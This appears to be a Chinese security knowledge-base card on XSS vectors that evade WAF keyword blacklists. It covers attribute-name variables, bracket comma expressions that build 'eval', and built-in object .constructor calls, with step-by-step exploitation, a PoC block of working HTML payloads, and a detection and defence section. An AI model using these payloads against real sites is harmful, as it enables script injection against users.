---
id: web-generic-xss-runtime-function-name-construction-vectors
title: XSS WAF 关键字过滤补充向量：元素属性名当变量、任意内置对象 .constructor 取 Function、方括号内逗号表达式拼函数名
type: scenario
domain: web
path: web/generic/xss
technique: xss-runtime-function-name-construction-vectors
tags:
- xss
- waf-bypass
- filter-bypass
- event-handler
- javascript
- constructor
- property-access
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1253
  verified_at: '2026-12-14T14:24:02+08:00'
  notes: 已对照原文核对；属性名变量 alt=al/lang=ert、方括号逗号表达式拼 eval、Set/Map/Array/clear.constructor 标签模板三条向量与原文 payload 一致；原文注明测试较早，部分规则可能失效
url: /docs/web/generic/xss/web-generic-xss-runtime-function-name-construction-vectors/
draft: false
kb_aliases:
- 属性名当变量 XSS
- alt=al lang=ert
- 内置对象 constructor 取 Function
- Set.constructor XSS
- 方括号逗号表达式 XSS
- top 属性最短引用
---

## 一句话结论

当 WAF 对 `alert`、`eval`、`Function`、`constructor` 等关键字以及引号字符串拼接做黑名单时，可以在 HTML 事件处理器里用三条运行时构造路径重建被拦的函数：把元素属性名当变量（`alt=al lang=ert` 拼出 `alert`，无需引号）、在方括号内用逗号表达式先赋值再拼函数名（`top[a='al',b='ev',b+a]` 得到 `eval`）、或借任意内置对象的 `.constructor` 直接取 Function 构造器（`Set.constructor('al'+'ert(1)')()`、``Set.constructor`al\x65rt` ``），全程不出现完整危险关键字。

## 原理

- **内联事件处理器的作用域包含元素属性**：`onerror`/`ontoggle` 等内联处理器执行时，作用域链会以 `with` 方式引入元素本身，元素属性名可作为变量读取。`<img src=1 alt=al lang=ert onerror=top[alt+lang](0)>` 中 `alt`、`lang` 分别取到字符串 `"al"`、`"ert"`，`top[alt+lang]` 即 `window["alert"]`——整个 payload 没有引号、没有出现 `alert` 字面量。
- **方括号内的逗号表达式**：方括号索引是表达式位置，`top[a='al',b='ev',b+a]` 会依次执行 `a='al'`、`b='ev'`，再求值 `b+a` 得到 `"eval"`，于是 `top[...]` 取到 `window.eval`；随后可传 `atob('...')`、八进制 `\141\154\145\162\164` 或 Unicode 转义字符串执行，避开 `alert` 关键字。
- **任意内置对象的 constructor 都是 Function**：JS 中函数对象由 `Function` 构造，`Set.constructor`、`Map.constructor`、`Array.constructor`、`WeakSet.constructor`、`clear.constructor` 等都指向 `Function`。`Set.constructor('al'+'ert(1)')()` 等价于 `Function('alert(1)')()`；`Set.constructor\`al\x65rt\x28/xss/\x29\`` 用标签模板传参，连圆括号都不需要。WAF 拦 `Function`/`eval` 关键字时，这些短的内置对象名通常不在规则里。
- **top 是最短的 window 引用**：`top`、`self`、`parent`、`frames`、`content`、`window` 都是 window 对象的引用，`top` 最短，适合长度受限或关键字（`window`）被拦的场景。
- **共同点**：WAF 匹配字面量关键字，浏览器在运行时才求值；只要函数名以“属性访问/构造函数”的形式在运行时拼出，静态规则就看不到完整特征。

## 触发条件

- 存在 HTML 注入点（反射/存储），WAF 对 `alert`、`eval`、`Function`、`window` 等做关键字黑名单，可能同时过滤引号或 `constructor` 字面量。
- 浏览器允许内联事件处理器执行（无严格 CSP 禁 `unsafe-inline`），事件可自动触发（如 `<details open ontoggle>`、`autofocus` + `onfocus`）。
- 目标函数是全局对象属性（`alert`、`prompt`、`eval`、`fetch` 等）。

## 利用步骤

1. 确认注入点与过滤规则：提交 `alert(1)`、`top['al'+'ert'](1)` 观察是否被拦，判断被拦的是函数名、引号还是拼接符。
2. 引号/拼接被拦时用属性变量：`<img src=1 alt=al lang=ert onerror=top[alt+lang](0)>`。
3. 需要 eval 但 `eval` 关键字被拦时用逗号表达式：`<details open ontoggle=top[a='al',b='ev',b+a]('prompt(1)')>`，再把载荷换成编码形式（`atob`、八进制、Unicode）。
4. `Function`/`eval` 都被拦时用内置对象 constructor：`<svg/onload=Set.constructor('al'+'ert(1)')()>`，括号被拦时改标签模板 ``<svg/onload=Set.constructor`al\x65rt\x28/xss/\x29`>``。
5. 长度受限时优先 `top` 代替 `window`，用最短内置对象（`Set`、`Map`）和标签模板压缩长度。

## PoC

```html
<!-- 属性名当变量：无引号拼出 alert -->
<img src=1 alt=al lang=ert onerror=top[alt+lang](0)>

<!-- 方括号逗号表达式拼出 eval（载荷本身需避开被拦关键字） -->
<details open ontoggle=top[a='al',b='ev',b+a]('prompt(1)')>

<!-- 内置对象 constructor 取 Function -->
<svg/onload=Set.constructor('al'+'ert(1)')()>
<svg/onload=Map.constructor('al'+'ert(1)')()>

<!-- 标签模板调用，无圆括号 -->
<svg/onload=Set.constructor`al\x65rt\x28/xss/\x29`>
<svg/onload=Array.constructor`al\x65rt\x28/xss/\x29`>
<svg/onload=clear.constructor`al\x65rt\x28/xss/\x29`>
```

说明：原文用 `<details open ontoggle=...>` 作为自动触发载体测试；文中注明测试距今较久，部分 WAF 规则可能已更新，需按目标实测。

## 变体与关联

- `top['al'+'ert']`、`self`/`parent`/`frames`/`window` 等价引用、八进制/十六进制/正则 source/`parseInt`+`toString(进制)` 重建关键字见 [[web-generic-xss-eval-blacklist-length-filter-bypass]]；本卡补的是属性变量、逗号表达式与内置 constructor 三条路径。
- 不用 eval/Function 的纯属性取值（`b[a]` 取 alert 函数）见 [[web-generic-xss-no-eval-string-to-function-window-property]]；标签模板无括号调用体系见 [[web-generic-xss-tagged-template-blacklist-bypass]]。
- 冷门事件 + 逗号表达式 + 长度截断的存储型场景见 [[web-generic-xss-waf-cold-event-comma-operator-truncation]]；四段拆分 fuzz 见 [[web-generic-xss-waf-component-fuzz-uncommon-tags-js-escape]]。
- 变体：`constructor` 字面量被拦时用 `this['con'+'structor']`；内置对象名被拦时换任意未被覆盖的全局对象（`Symbol.constructor` 等）。

## 检测与防御

- 检测：事件处理器中出现多个属性名相加（`[alt+lang]`）、方括号内的赋值逗号表达式（`[a='...',b='...'`）、内置对象名紧跟 `.constructor` 或反引号。
- 防御：上下文输出编码优先于黑名单；CSP 禁止内联事件处理器与 `unsafe-inline`；WAF 基于 HTML/JS 解析而非纯正则，覆盖属性名变量与 constructor 链特征。
